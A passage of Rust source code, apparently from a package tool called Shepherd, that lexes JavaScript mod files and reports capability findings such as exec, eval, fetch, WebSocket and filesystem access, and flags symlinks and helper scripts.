use std::fs;
use std::path::{Component, Path, PathBuf};

use crate::error::{Result, ShepherdError};
use crate::herdr;
use crate::model::{CapabilityFinding, CapabilityKind, DiscoveredPackage};

const JS_EXTENSIONS: &[&str] = &["js", "mjs", "cjs"];
const BENIGN_ASSET_EXTENSIONS: &[&str] =
    &["json", "svg", "png", "jpg", "jpeg", "webp", "md", "txt"];
const BENIGN_EXTENSIONLESS_NAMES: &[&str] = &[
    "license",
    "notice",
    "readme",
    "authors",
    "changelog",
    ".ds_store",
    ".gitignore",
    ".gitkeep",
];
const CAPABILITY_ORDER: &[CapabilityKind] = &[
    CapabilityKind::Exec,
    CapabilityKind::HerdrCore,
    CapabilityKind::NetworkFetch,
    CapabilityKind::Filesystem,
    CapabilityKind::HelperScript,
];

/// Perform a static capability audit across all mod directories of a discovered package.
///
/// # Security Contract
///
/// Herdr-generated support files (`jsconfig.json`, `*.d.ts`) are skipped during static auditing
/// because [`crate::discovery::discover_repo`] treats any committed `jsconfig.json` or `*.d.ts`
/// file as a fatal [`crate::discovery::IssueSeverity::Error`]. Callers (such as `validate` and
/// pre-install checks) must enforce discovery errors before trusting audit output, since a JS
/// loader could otherwise import a crafted `.d.ts` file.
pub fn audit_package(repo_root: &Path, pkg: &DiscoveredPackage) -> Result<Vec<CapabilityFinding>> {
    let mut findings = Vec::new();
    for mod_dir_rel in &pkg.mod_dirs {
        if mod_dir_rel.is_absolute()
            || mod_dir_rel
                .components()
                .any(|c| matches!(c, Component::ParentDir))
        {
            return Err(ShepherdError::ValidationFailed {
                target: pkg.name.clone(),
                details: format!(
                    "mod directory path must be relative without '..': {}",
                    mod_dir_rel.display()
                ),
            });
        }
        let full_mod_dir = repo_root.join(mod_dir_rel);
        findings.extend(audit_mod_dir(&full_mod_dir, mod_dir_rel)?);
    }
    Ok(findings)
}

/// Perform a static capability audit on a single mod directory.
///
/// Paths reported in [`CapabilityFinding::file`] are prefixed with `rel_prefix`.
/// Symlinks are not followed and emit a [`CapabilityKind::HelperScript`] finding (`"symlink (not audited)"`).
///
/// # Security Contract
///
/// Herdr-generated support files (`jsconfig.json`, `*.d.ts`) are skipped here under the contract
/// that callers run [`crate::discovery::discover_repo`] and reject any package containing leaked
/// `jsconfig.json` or `*.d.ts` errors before executing or installing it.
pub fn audit_mod_dir(mod_dir: &Path, rel_prefix: &Path) -> Result<Vec<CapabilityFinding>> {
    let mut findings = Vec::new();
    walk_mod_dir(mod_dir, rel_prefix, &mut findings)?;
    Ok(findings)
}

/// Return a deterministic, deduplicated list of capability kinds present in `findings`.
pub fn unique_capabilities(findings: &[CapabilityFinding]) -> Vec<CapabilityKind> {
    CAPABILITY_ORDER
        .iter()
        .copied()
        .filter(|kind| findings.iter().any(|f| f.kind == *kind))
        .collect()
}

fn walk_mod_dir(
    dir: &Path,
    rel_prefix: &Path,
    findings: &mut Vec<CapabilityFinding>,
) -> Result<()> {
    let mut entries = Vec::new();
    for entry in fs::read_dir(dir)? {
        let entry = entry?;
        let file_type = entry.file_type()?;
        let name = entry.file_name().to_string_lossy().into_owned();
        entries.push((name, entry.path(), file_type));
    }
    entries.sort_by(|a, b| a.0.cmp(&b.0));

    for (name, path, file_type) in entries {
        let rel_path = join_rel(rel_prefix, &name);
        if file_type.is_symlink() {
            push_finding(
                findings,
                CapabilityKind::HelperScript,
                &rel_path,
                None,
                "symlink (not audited)".to_string(),
            );
            continue;
        }
        if file_type.is_dir() {
            walk_mod_dir(&path, &rel_path, findings)?;
        } else if file_type.is_file() {
            if herdr::is_herdr_generated_file(&name) {
                continue;
            }
            audit_file(&path, &rel_path, &name, findings)?;
        }
    }

    Ok(())
}

fn audit_file(
    full_path: &Path,
    rel_path: &Path,
    file_name: &str,
    findings: &mut Vec<CapabilityFinding>,
) -> Result<()> {
    let ext = Path::new(file_name)
        .extension()
        .and_then(|e| e.to_str())
        .map(str::to_ascii_lowercase);

    if let Some(ref ext) = ext {
        if JS_EXTENSIONS.contains(&ext.as_str()) {
            let bytes = fs::read(full_path)?;
            let source = String::from_utf8_lossy(&bytes);
            audit_js_source(&source, rel_path, findings);
            return Ok(());
        }
        if BENIGN_ASSET_EXTENSIONS.contains(&ext.as_str()) {
            return Ok(());
        }

        push_finding(
            findings,
            CapabilityKind::HelperScript,
            rel_path,
            None,
            format!("non-JS helper file or script (.{ext})"),
        );

        let bytes = fs::read(full_path)?;
        if is_probably_text(&bytes) {
            let text = String::from_utf8_lossy(&bytes);
            audit_script_for_hc(&text, rel_path, findings);
        }
        return Ok(());
    }

    // Extensionless file: inspect header, executable bit, and known doc filenames.
    let bytes = fs::read(full_path)?;
    let has_shebang = bytes.starts_with(b"#!");
    let is_exec_binary = has_executable_magic(&bytes);
    let is_exec_perm = has_executable_permission(full_path);
    let is_benign_doc = BENIGN_EXTENSIONLESS_NAMES
        .iter()
        .any(|allowed| file_name.eq_ignore_ascii_case(allowed));

    if has_shebang || is_exec_binary || is_exec_perm || !is_benign_doc {
        let detail = if has_shebang {
            "extensionless helper script (shebang)".to_string()
        } else if is_exec_binary {
            "extensionless executable binary".to_string()
        } else if is_exec_perm {
            "extensionless executable file".to_string()
        } else {
            "extensionless helper file".to_string()
        };
        push_finding(
            findings,
            CapabilityKind::HelperScript,
            rel_path,
            None,
            detail,
        );

        if is_probably_text(&bytes) {
            let text = String::from_utf8_lossy(&bytes);
            audit_script_for_hc(&text, rel_path, findings);
        }
    }

    Ok(())
}

fn push_finding(
    findings: &mut Vec<CapabilityFinding>,
    kind: CapabilityKind,
    file: &Path,
    line: Option<usize>,
    detail: String,
) {
    push_finding_with(findings, kind, file, line, detail, None);
}

fn push_finding_with(
    findings: &mut Vec<CapabilityFinding>,
    kind: CapabilityKind,
    file: &Path,
    line: Option<usize>,
    detail: String,
    evidence: Option<String>,
) {
    if findings
        .iter()
        .any(|f| f.kind == kind && f.file == file && f.line == line)
    {
        return;
    }
    findings.push(CapabilityFinding {
        kind,
        file: file.to_path_buf(),
        line,
        detail,
        evidence,
    });
}

const MAX_EVIDENCE_CHARS: usize = 200;
const MAX_EVIDENCE_SCAN: usize = 800;

/// The call that starts at `offset` in `code`, as written: `exec("git", ["status"])`.
///
/// `code` has comments blanked but string literals intact. Returns `None` when there is no
/// call there or its parentheses do not balance within a small window. The result comes from
/// an untrusted package, so control characters (terminal escapes) and bidirectional-override
/// characters (which can make text display differently from what it says) are removed, and
/// the length is capped.
fn call_evidence(code: &str, offset: usize) -> Option<String> {
    let tail = code.get(offset..)?;
    let open = tail.find('(')?;
    let callee = tail[..open].trim();
    let callee_ok = !callee.is_empty()
        && callee.len() <= 64
        && callee
            .chars()
            .all(|c| c.is_alphanumeric() || matches!(c, '_' | '$' | '.' | ' '));
    if !callee_ok {
        return None;
    }

    let mut depth = 0usize;
    let mut quote: Option<char> = None;
    let mut escaped = false;
    let mut end = None;
    for (n, (i, c)) in tail[open..].char_indices().enumerate() {
        if n > MAX_EVIDENCE_SCAN {
            break;
        }
        if let Some(q) = quote {
            if escaped {
                escaped = false;
            } else if c == '\\' {
                escaped = true;
            } else if c == q {
                quote = None;
            }
            continue;
        }
        match c {
            '"' | '\'' | '`' => quote = Some(c),
            '(' | '[' | '{' => depth += 1,
            ')' | ']' | '}' => {
                depth = depth.saturating_sub(1);
                if depth == 0 {
                    end = Some(open + i + c.len_utf8());
                    break;
                }
            }
            _ => {}
        }
    }
    let call = format!("{callee}{}", &tail[open..end?]);
    let cleaned: String = call
        .chars()
        .map(|c| if c.is_whitespace() { ' ' } else { c })
        .filter(|c| !c.is_control() && !is_bidi_control(*c))
        .collect();
    let mut out = String::new();
    let mut last_space = false;
    for c in cleaned.chars() {
        if c == ' ' && last_space {
            continue;
        }
        last_space = c == ' ';
        out.push(c);
    }
    let out = out.trim().to_string();
    if out.chars().count() > MAX_EVIDENCE_CHARS {
        let cut: String = out.chars().take(MAX_EVIDENCE_CHARS).collect();
        return Some(format!("{cut}…"));
    }
    Some(out)
}

/// Byte offset in `to` of the character at byte `offset` in `from`. The two buffers hold the
/// same characters in the same order but may encode some of them with different byte widths.
fn same_char_offset(from: &str, to: &str, offset: usize) -> Option<usize> {
    let idx = from.get(..offset)?.chars().count();
    to.char_indices().nth(idx).map(|(i, _)| i)
}

fn is_bidi_control(c: char) -> bool {
    matches!(c, '\u{200E}' | '\u{200F}' | '\u{202A}'..='\u{202E}' | '\u{2066}'..='\u{2069}')
}

#[derive(Debug, Default)]
struct AnalyzedLine {
    line_no: usize,
    strings: Vec<String>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum LexState {
    Code,
    SingleQuote,
    DoubleQuote,
    Template,
    TemplateExpr(usize),
    Regex { in_class: bool },
    LineComment,
    BlockComment,
}

fn analyze_js_lines(source: &str) -> (String, String, Vec<AnalyzedLine>) {
    let mut lines: Vec<AnalyzedLine> = Vec::new();
    let mut current = AnalyzedLine {
        line_no: 1,
        ..AnalyzedLine::default()
    };
    let mut full_stripped = String::with_capacity(source.len());
    let mut full_code = String::with_capacity(source.len());
    let mut current_string = String::new();
    let mut stack: Vec<LexState> = vec![LexState::Code];

    let bytes = source.as_bytes();
    let mut i = 0;

    while i < bytes.len() {
        let state = *stack.last().unwrap_or(&LexState::Code);
        let b = bytes[i];

        if b == b'\n' {
            if matches!(
                state,
                LexState::SingleQuote | LexState::DoubleQuote | LexState::Template
            ) && !current_string.is_empty()
            {
                current.strings.push(std::mem::take(&mut current_string));
            }
            if matches!(state, LexState::LineComment | LexState::Regex { .. }) {
                stack.pop();
            }
            full_stripped.push('\n');
            full_code.push('\n');
            let next_line = current.line_no + 1;
            lines.push(current);
            current = AnalyzedLine {
                line_no: next_line,
                ..AnalyzedLine::default()
            };
            i += 1;
            continue;
        }

        if b == b'\r' {
            i += 1;
            continue;
        }

        match state {
            LexState::LineComment => {
                full_stripped.push(' ');
                full_code.push(' ');
                i += 1;
            }
            LexState::BlockComment => {
                if b == b'*' && i + 1 < bytes.len() && bytes[i + 1] == b'/' {
                    full_stripped.push_str("  ");
                    full_code.push_str("  ");
                    stack.pop();
                    i += 2;
                } else {
                    full_stripped.push(' ');
                    full_code.push(' ');
                    i += 1;
                }
            }
            LexState::SingleQuote | LexState::DoubleQuote => {
                let quote = if state == LexState::SingleQuote {
                    b'\''
                } else {
                    b'"'
                };
                if b == b'\\' && i + 1 < bytes.len() && bytes[i + 1] != b'\n' {
                    let next_ch = next_char(source, i + 1);
                    full_stripped.push('\\');
                    full_stripped.push(next_ch);
                    full_code.push_str("  ");
                    current_string.push('\\');
                    current_string.push(next_ch);
                    i += 1 + next_ch.len_utf8();
                } else if b == quote {
                    let qch = quote as char;
                    full_stripped.push(qch);
                    full_code.push(qch);
                    current.strings.push(std::mem::take(&mut current_string));
                    stack.pop();
                    i += 1;
                } else {
                    let ch = next_char(source, i);
                    full_stripped.push(ch);
                    full_code.push(' ');
                    current_string.push(ch);
                    i += ch.len_utf8();
                }
            }
            LexState::Template => {
                if b == b'\\' && i + 1 < bytes.len() && bytes[i + 1] != b'\n' {
                    let next_ch = next_char(source, i + 1);
                    full_stripped.push('\\');
                    full_stripped.push(next_ch);
                    full_code.push_str("  ");
                    current_string.push('\\');
                    current_string.push(next_ch);
                    i += 1 + next_ch.len_utf8();
                } else if b == b'`' {
                    full_stripped.push('`');
                    full_code.push('`');
                    current.strings.push(std::mem::take(&mut current_string));
                    stack.pop();
                    i += 1;
                } else if b == b'$' && i + 1 < bytes.len() && bytes[i + 1] == b'{' {
                    full_stripped.push_str("${");
                    full_code.push_str("  ");
                    if !current_string.is_empty() {
                        current.strings.push(std::mem::take(&mut current_string));
                    }
                    stack.push(LexState::TemplateExpr(0));
                    i += 2;
                } else {
                    let ch = next_char(source, i);
                    full_stripped.push(ch);
                    full_code.push(' ');
                    current_string.push(ch);
                    i += ch.len_utf8();
                }
            }
            LexState::Regex { in_class } => {
                if b == b'\\' && i + 1 < bytes.len() && bytes[i + 1] != b'\n' {
                    let next_ch = next_char(source, i + 1);
                    full_stripped.push('\\');
                    full_stripped.push(next_ch);
                    full_code.push_str("  ");
                    i += 1 + next_ch.len_utf8();
                } else if b == b'[' && !in_class {
                    if let Some(LexState::Regex { in_class }) = stack.last_mut() {
                        *in_class = true;
                    }
                    full_stripped.push('[');
                    full_code.push(' ');
                    i += 1;
                } else if b == b']' && in_class {
                    if let Some(LexState::Regex { in_class }) = stack.last_mut() {
                        *in_class = false;
                    }
                    full_stripped.push(']');
                    full_code.push(' ');
                    i += 1;
                } else if b == b'/' && !in_class {
                    full_stripped.push('/');
                    full_code.push('/');
                    stack.pop();
                    i += 1;
                } else {
                    let ch = next_char(source, i);
                    full_stripped.push(ch);
                    full_code.push(' ');
                    i += ch.len_utf8();
                }
            }
            LexState::Code | LexState::TemplateExpr(_) => {
                if b == b'/' && i + 1 < bytes.len() && bytes[i + 1] == b'/' {
                    full_stripped.push_str("  ");
                    full_code.push_str("  ");
                    stack.push(LexState::LineComment);
                    i += 2;
                } else if b == b'/' && i + 1 < bytes.len() && bytes[i + 1] == b'*' {
                    full_stripped.push_str("  ");
                    full_code.push_str("  ");
                    stack.push(LexState::BlockComment);
                    i += 2;
                } else if b == b'/' && can_start_regex_literal(&full_stripped) {
                    full_stripped.push('/');
                    full_code.push('/');
                    stack.push(LexState::Regex { in_class: false });
                    i += 1;
                } else if b == b'\'' {
                    full_stripped.push('\'');
                    full_code.push('\'');
                    current_string.clear();
                    stack.push(LexState::SingleQuote);
                    i += 1;
                } else if b == b'"' {
                    full_stripped.push('"');
                    full_code.push('"');
                    current_string.clear();
                    stack.push(LexState::DoubleQuote);
                    i += 1;
                } else if b == b'`' {
                    full_stripped.push('`');
                    full_code.push('`');
                    current_string.clear();
                    stack.push(LexState::Template);
                    i += 1;
                } else if b == b'{' {
                    if let Some(LexState::TemplateExpr(depth)) = stack.last_mut() {
                        *depth += 1;
                    }
                    full_stripped.push('{');
                    full_code.push('{');
                    i += 1;
                } else if b == b'}' {
                    if let Some(LexState::TemplateExpr(depth)) = stack.last_mut() {
                        if *depth == 0 {
                            stack.pop();
                            current_string.clear();
                            full_stripped.push('}');
                            full_code.push(' ');
                            i += 1;
                            continue;
                        }
                        *depth -= 1;
                    }
                    full_stripped.push('}');
                    full_code.push('}');
                    i += 1;
                } else {
                    let ch = next_char(source, i);
                    full_stripped.push(ch);
                    full_code.push(ch);
                    i += ch.len_utf8();
                }
            }
        }
    }

    if !current_string.is_empty() {
        current.strings.push(current_string);
    }
    if !current.strings.is_empty() {
        lines.push(current);
    }

    (full_stripped, full_code, lines)
}

fn can_start_regex_literal(preceding: &str) -> bool {
    let trimmed = preceding.trim_end();
    let Some(last) = trimmed.bytes().last() else {
        return true;
    };
    if matches!(
        last,
        b'(' | b'['
            | b'{'
            | b','
            | b';'
            | b':'
            | b'='
            | b'!'
            | b'&'
            | b'|'
            | b'?'
            | b'+'
            | b'-'
            | b'*'
            | b'%'
            | b'^'
            | b'~'
            | b'<'
            | b'>'
    ) {
        return true;
    }
    if is_ident_char(last) {
        let word_start = trimmed
            .bytes()
            .rposition(|b| !is_ident_char(b))
            .map_or(0, |idx| idx + 1);
        let word = &trimmed[word_start..];
        return matches!(
            word,
            "return"
                | "throw"
                | "case"
                | "typeof"
                | "void"
                | "delete"
                | "in"
                | "instanceof"
                | "new"
                | "yield"
                | "await"
                | "of"
        );
    }
    false
}

fn next_char(s: &str, byte_idx: usize) -> char {
    s[byte_idx..].chars().next().unwrap_or('\0')
}

fn audit_js_source(source: &str, rel_path: &Path, findings: &mut Vec<CapabilityFinding>) {
    let (stripped, full_code, lines) = analyze_js_lines(source);
    let mut file_findings = Vec::new();
    let mut herdr_namespaces = audit_js_imports(&stripped, rel_path, &mut file_findings);

    // Dynamic `require(...)` and `import(...)` across single or multiple lines,
    // also recording any local alias bound to `require("herdr")` or `import("herdr")`.
    audit_module_calls(
        &stripped,
        rel_path,
        &mut herdr_namespaces,
        &mut file_findings,
    );

    let push_at = |out: &mut Vec<CapabilityFinding>,
                   kind: CapabilityKind,
                   src: &str,
                   offsets: Vec<usize>,
                   detail: &str| {
        for offset in offsets {
            let line_no = Some(line_number_at(src, offset));
            // `src` has string contents blanked; the evidence is read from `stripped`, which keeps
            // them, at the same character position.
            let evidence = (detail.starts_with("invokes `") || detail.starts_with("constructs `"))
                .then(|| {
                    let at = same_char_offset(src, &stripped, offset)?;
                    call_evidence(&stripped, at)
                })
                .flatten();
            push_finding_with(out, kind, rel_path, line_no, detail.to_string(), evidence);
        }
    };

    // Exec: standalone `exec(`, `herdr.exec(`, `<ns>.exec(`, `child_process.exec(`,
    // computed property access on a `"herdr"` alias (`h[...]`), or dynamic code evaluation
    // (`eval(...)`, `new Function(...)`, `Function(...)`) — including across line breaks.
    push_at(
        &mut file_findings,
        CapabilityKind::Exec,
        &full_code,
        find_standalone_calls(&full_code, "exec"),
        "invokes `exec()`",
    );
    for receiver in ["herdr", "child_process"] {
        push_at(
            &mut file_findings,
            CapabilityKind::Exec,
            &full_code,
            find_member_calls(&full_code, receiver, "exec"),
            "invokes `exec()`",
        );
    }
    for ns in &herdr_namespaces {
        push_at(
            &mut file_findings,
            CapabilityKind::Exec,
            &full_code,
            find_member_calls(&full_code, ns, "exec"),
            "invokes `exec()`",
        );
    }

    push_at(
        &mut file_findings,
        CapabilityKind::Exec,
        &full_code,
        find_computed_accesses(&full_code, "herdr"),
        "computed property access on \"herdr\" module",
    );
    for ns in &herdr_namespaces {
        push_at(
            &mut file_findings,
            CapabilityKind::Exec,
            &full_code,
            find_computed_accesses(&full_code, ns),
            "computed property access on \"herdr\" module",
        );
    }

    push_at(
        &mut file_findings,
        CapabilityKind::Exec,
        &full_code,
        find_standalone_calls(&full_code, "eval"),
        "invokes dynamic code evaluation (`eval`)",
    );
    push_at(
        &mut file_findings,
        CapabilityKind::Exec,
        &full_code,
        find_indirect_eval_calls(&full_code),
        "invokes dynamic code evaluation (`eval`)",
    );
    for receiver in ["globalThis", "window", "self"] {
        push_at(
            &mut file_findings,
            CapabilityKind::Exec,
            &full_code,
            find_member_calls(&full_code, receiver, "eval"),
            "invokes dynamic code evaluation (`eval`)",
        );
    }

    push_at(
        &mut file_findings,
        CapabilityKind::Exec,
        &full_code,
        find_standalone_calls(&full_code, "Function"),
        "invokes dynamic code evaluation (`Function`)",
    );
    push_at(
        &mut file_findings,
        CapabilityKind::Exec,
        &full_code,
        find_new_constructors(&full_code, "Function"),
        "invokes dynamic code evaluation (`Function`)",
    );
    for receiver in ["globalThis", "window", "self"] {
        push_at(
            &mut file_findings,
            CapabilityKind::Exec,
            &full_code,
            find_member_calls(&full_code, receiver, "Function"),
            "invokes dynamic code evaluation (`Function`)",
        );
    }

    // HerdrCore: standalone `hc(`, `herdr.hc(`, `<ns>.hc(`, or `hc ` / `exec("hc", ...)` in strings
    push_at(
        &mut file_findings,
        CapabilityKind::HerdrCore,
        &full_code,
        find_standalone_calls(&full_code, "hc"),
        "invokes `hc()`",
    );
    push_at(
        &mut file_findings,
        CapabilityKind::HerdrCore,
        &full_code,
        find_member_calls(&full_code, "herdr", "hc"),
        "invokes `hc()`",
    );
    for ns in &herdr_namespaces {
        push_at(
            &mut file_findings,
            CapabilityKind::HerdrCore,
            &full_code,
            find_member_calls(&full_code, ns, "hc"),
            "invokes `hc()`",
        );
    }
    push_at(
        &mut file_findings,
        CapabilityKind::HerdrCore,
        &stripped,
        find_exec_hc_commands(&stripped),
        "invokes `hc` CLI command",
    );

    // NetworkFetch: `fetch(`, `globalThis.fetch(`, `new WebSocket(`, `new XMLHttpRequest(`
    push_at(
        &mut file_findings,
        CapabilityKind::NetworkFetch,
        &full_code,
        find_standalone_calls(&full_code, "fetch"),
        "invokes `fetch()`",
    );
    for receiver in ["globalThis", "window", "self", "herdr"] {
        push_at(
            &mut file_findings,
            CapabilityKind::NetworkFetch,
            &full_code,
            find_member_calls(&full_code, receiver, "fetch"),
            "invokes `fetch()`",
        );
    }
    for ns in &herdr_namespaces {
        push_at(
            &mut file_findings,
            CapabilityKind::NetworkFetch,
            &full_code,
            find_member_calls(&full_code, ns, "fetch"),
            "invokes `fetch()`",
        );
    }
    push_at(
        &mut file_findings,
        CapabilityKind::NetworkFetch,
        &full_code,
        find_new_constructors(&full_code, "WebSocket"),
        "constructs `new WebSocket()`",
    );
    push_at(
        &mut file_findings,
        CapabilityKind::NetworkFetch,
        &full_code,
        find_new_constructors(&full_code, "XMLHttpRequest"),
        "constructs `new XMLHttpRequest()`",
    );

    // Filesystem: `readTextFile(`, `writeTextFile(`, `watchFolder(`, or `fs/promises` string
    push_at(
        &mut file_findings,
        CapabilityKind::Filesystem,
        &full_code,
        find_calls_any_receiver(&full_code, "readTextFile"),
        "invokes `readTextFile()`",
    );
    push_at(
        &mut file_findings,
        CapabilityKind::Filesystem,
        &full_code,
        find_calls_any_receiver(&full_code, "writeTextFile"),
        "invokes `writeTextFile()`",
    );
    push_at(
        &mut file_findings,
        CapabilityKind::Filesystem,
        &full_code,
        find_calls_any_receiver(&full_code, "watchFolder"),
        "invokes `watchFolder()`",
    );

    // String-literal checks (`hc ` CLI commands and `fs/promises` references)
    for line in &lines {
        let line_no = Some(line.line_no);
        if line.strings.iter().any(|s| contains_hc_cli_invocation(s)) {
            push_finding(
                &mut file_findings,
                CapabilityKind::HerdrCore,
                rel_path,
                line_no,
                "invokes `hc` CLI command".to_string(),
            );
        }
        if line
            .strings
            .iter()
            .any(|s| s == "fs/promises" || s == "node:fs/promises")
        {
            push_finding(
                &mut file_findings,
                CapabilityKind::Filesystem,
                rel_path,
                line_no,
                "references `fs/promises`".to_string(),
            );
        }
    }

    file_findings.sort_by_key(|f| f.line.unwrap_or(usize::MAX));
    for finding in file_findings {
        push_finding_with(
            findings,
            finding.kind,
            &finding.file,
            finding.line,
            finding.detail,
            finding.evidence,
        );
    }
}

/// Parse static ES `import ... from "..."` statements (including multi-line imports)
/// and return any namespace aliases imported from `"herdr"`.
fn audit_js_imports(
    stripped: &str,
    rel_path: &Path,
    findings: &mut Vec<CapabilityFinding>,
) -> Vec<String> {
    let mut herdr_namespaces = Vec::new();
    let bytes = stripped.as_bytes();
    let mut pos = 0;

    while let Some(rel_idx) = find_keyword(&stripped[pos..], "import") {
        let import_start = pos + rel_idx;
        let after_import = skip_ws(stripped, import_start + "import".len());
        if after_import >= bytes.len() {
            break;
        }
        // Dynamic `import(...)` is handled by `audit_module_calls_on_line`.
        if bytes[after_import] == b'(' {
            pos = after_import + 1;
            continue;
        }

        if let Some((module_name, end_quote)) = parse_quoted_string(stripped, after_import) {
            let import_line = line_number_at(stripped, import_start);
            match module_name.as_str() {
                "fs/promises" | "node:fs/promises" | "fs" | "node:fs" => push_finding(
                    findings,
                    CapabilityKind::Filesystem,
                    rel_path,
                    Some(import_line),
                    format!("imports `{module_name}`"),
                ),
                "child_process" | "node:child_process" => push_finding(
                    findings,
                    CapabilityKind::Exec,
                    rel_path,
                    Some(import_line),
                    format!("imports `{module_name}`"),
                ),
                _ => {}
            }
            pos = end_quote;
            continue;
        }

        // Find the `from` keyword before the next `;` or end of statement.
        let stmt_end = find_import_statement_end(stripped, after_import);
        let stmt = &stripped[after_import..stmt_end];

        if let Some(from_rel) = find_keyword(stmt, "from") {
            let clause = &stmt[..from_rel];
            let after_from = skip_ws(stmt, from_rel + "from".len());
            if let Some((module_name, _)) = parse_quoted_string(stmt, after_from) {
                let import_line = line_number_at(stripped, import_start);
                match module_name.as_str() {
                    "herdr" => {
                        if let Some(default_alias) = parse_default_import_alias(clause)
                            && !herdr_namespaces.contains(&default_alias)
                        {
                            herdr_namespaces.push(default_alias);
                        }
                        if let Some(ns) = parse_namespace_alias(clause)
                            && !herdr_namespaces.contains(&ns)
                        {
                            herdr_namespaces.push(ns);
                        }
                        if let (Some(open_brace), Some(close_brace)) =
                            (clause.find('{'), clause.rfind('}'))
                            && open_brace < close_brace
                        {
                            let inside = &clause[open_brace + 1..close_brace];
                            let inside_base = after_import + open_brace + 1;
                            for (offset, item) in split_with_offsets(inside, ',') {
                                let trimmed = item.trim();
                                if trimmed.is_empty() {
                                    continue;
                                }
                                let imported_ident = trimmed
                                    .split(|c: char| c.is_ascii_whitespace())
                                    .next()
                                    .unwrap_or("")
                                    .trim_matches(|c| c == '"' || c == '\'');
                                let item_line = line_number_at(
                                    stripped,
                                    inside_base + offset + leading_ws_len(item),
                                );
                                match imported_ident {
                                    "exec" => push_finding(
                                        findings,
                                        CapabilityKind::Exec,
                                        rel_path,
                                        Some(item_line),
                                        "imports `exec` from \"herdr\"".to_string(),
                                    ),
                                    "hc" => push_finding(
                                        findings,
                                        CapabilityKind::HerdrCore,
                                        rel_path,
                                        Some(item_line),
                                        "imports `hc` from \"herdr\"".to_string(),
                                    ),
                                    "fetch" => push_finding(
                                        findings,
                                        CapabilityKind::NetworkFetch,
                                        rel_path,
                                        Some(item_line),
                                        "imports `fetch` from \"herdr\"".to_string(),
                                    ),
                                    "readTextFile" | "writeTextFile" | "watchFolder" => {
                                        push_finding(
                                            findings,
                                            CapabilityKind::Filesystem,
                                            rel_path,
                                            Some(item_line),
                                            format!("imports `{imported_ident}` from \"herdr\""),
                                        );
                                    }
                                    _ => {}
                                }
                            }
                        }
                    }
                    "fs/promises" | "node:fs/promises" | "fs" | "node:fs" => {
                        push_finding(
                            findings,
                            CapabilityKind::Filesystem,
                            rel_path,
                            Some(import_line),
                            format!("imports `{module_name}`"),
                        );
                    }
                    "child_process" | "node:child_process" => {
                        push_finding(
                            findings,
                            CapabilityKind::Exec,
                            rel_path,
                            Some(import_line),
                            format!("imports `{module_name}`"),
                        );
                    }
                    _ => {}
                }
            }
        }

        pos = stmt_end.max(after_import + 1);
    }

    herdr_namespaces
}

fn audit_module_calls(
    stripped: &str,
    rel_path: &Path,
    herdr_namespaces: &mut Vec<String>,
    findings: &mut Vec<CapabilityFinding>,
) {
    for callee in ["require", "import"] {
        let mut search_from = 0;
        while let Some(rel) = find_keyword(&stripped[search_from..], callee) {
            let start = search_from + rel;
            if let Some(after_open) = skip_call_open(stripped, start + callee.len()) {
                let arg_start = skip_ws(stripped, after_open);
                if let Some((specifier, _)) = parse_quoted_string(stripped, arg_start) {
                    let line_no = Some(line_number_at(stripped, start));
                    match specifier.as_str() {
                        "herdr" => {
                            push_finding(
                                findings,
                                CapabilityKind::Exec,
                                rel_path,
                                line_no,
                                format!("dynamic {callee}(\"herdr\")"),
                            );
                            if let Some(alias) = parse_assigned_ident_before(stripped, start)
                                && !herdr_namespaces.contains(&alias)
                            {
                                herdr_namespaces.push(alias);
                            }
                        }
                        "fs/promises" | "node:fs/promises" | "fs" | "node:fs" => push_finding(
                            findings,
                            CapabilityKind::Filesystem,
                            rel_path,
                            line_no,
                            format!("{callee}(\"{specifier}\")"),
                        ),
                        "child_process" | "node:child_process" => push_finding(
                            findings,
                            CapabilityKind::Exec,
                            rel_path,
                            line_no,
                            format!("{callee}(\"{specifier}\")"),
                        ),
                        _ => {}
                    }
                }
            }
            search_from = start + callee.len();
        }
    }
}

fn audit_script_for_hc(text: &str, rel_path: &Path, findings: &mut Vec<CapabilityFinding>) {
    for (idx, raw_line) in text.lines().enumerate() {
        let trimmed = raw_line.trim();
        if trimmed.is_empty()
            || trimmed.starts_with('#')
            || trimmed.starts_with("::")
            || trimmed.to_ascii_lowercase().starts_with("rem ")
        {
            continue;
        }
        if contains_hc_cli_invocation(trimmed)
            || trimmed.contains("\"hc\",")
            || trimmed.contains("'hc',")
        {
            push_finding(
                findings,
                CapabilityKind::HerdrCore,
                rel_path,
                Some(idx + 1),
                "invokes `hc` CLI command in helper script".to_string(),
            );
        }
    }
}

fn is_ident_char(b: u8) -> bool {
    b.is_ascii_alphanumeric() || b == b'_' || b == b'$'
}

fn find_keyword(haystack: &str, keyword: &str) -> Option<usize> {
    let bytes = haystack.as_bytes();
    let kw_len = keyword.len();
    let mut start = 0;

    while let Some(rel) = haystack[start..].find(keyword) {
        let idx = start + rel;
        let before_ok = idx == 0 || !is_ident_char(bytes[idx - 1]);
        let after_idx = idx + kw_len;
        let after_ok = after_idx >= bytes.len() || !is_ident_char(bytes[after_idx]);
        if before_ok && after_ok {
            return Some(idx);
        }
        start = idx + 1;
    }

    None
}

fn skip_call_open(s: &str, idx: usize) -> Option<usize> {
    let bytes = s.as_bytes();
    let mut cursor = skip_ws(s, idx);
    if bytes.get(cursor) == Some(&b'?') && bytes.get(cursor + 1) == Some(&b'.') {
        cursor = skip_ws(s, cursor + 2);
    }
    if bytes.get(cursor) == Some(&b'(') {
        Some(cursor + 1)
    } else {
        None
    }
}

fn skip_member_dot(s: &str, idx: usize) -> Option<usize> {
    let bytes = s.as_bytes();
    let cursor = skip_ws(s, idx);
    if bytes.get(cursor) == Some(&b'?') && bytes.get(cursor + 1) == Some(&b'.') {
        Some(skip_ws(s, cursor + 2))
    } else if bytes.get(cursor) == Some(&b'.') {
        Some(skip_ws(s, cursor + 1))
    } else {
        None
    }
}

fn find_standalone_calls(code: &str, name: &str) -> Vec<usize> {
    let bytes = code.as_bytes();
    let mut matches = Vec::new();
    let mut pos = 0;
    while let Some(rel) = find_keyword(&code[pos..], name) {
        let idx = pos + rel;
        let preceded_by_dot = prev_non_ws_byte(bytes, idx) == Some(b'.');
        if !preceded_by_dot && skip_call_open(code, idx + name.len()).is_some() {
            matches.push(idx);
        }
        pos = idx + name.len();
    }
    matches
}

fn find_indirect_eval_calls(code: &str) -> Vec<usize> {
    let bytes = code.as_bytes();
    let mut matches = Vec::new();
    let mut pos = 0;
    while let Some(rel) = find_keyword(&code[pos..], "eval") {
        let idx = pos + rel;
        let after = skip_ws(code, idx + 4);
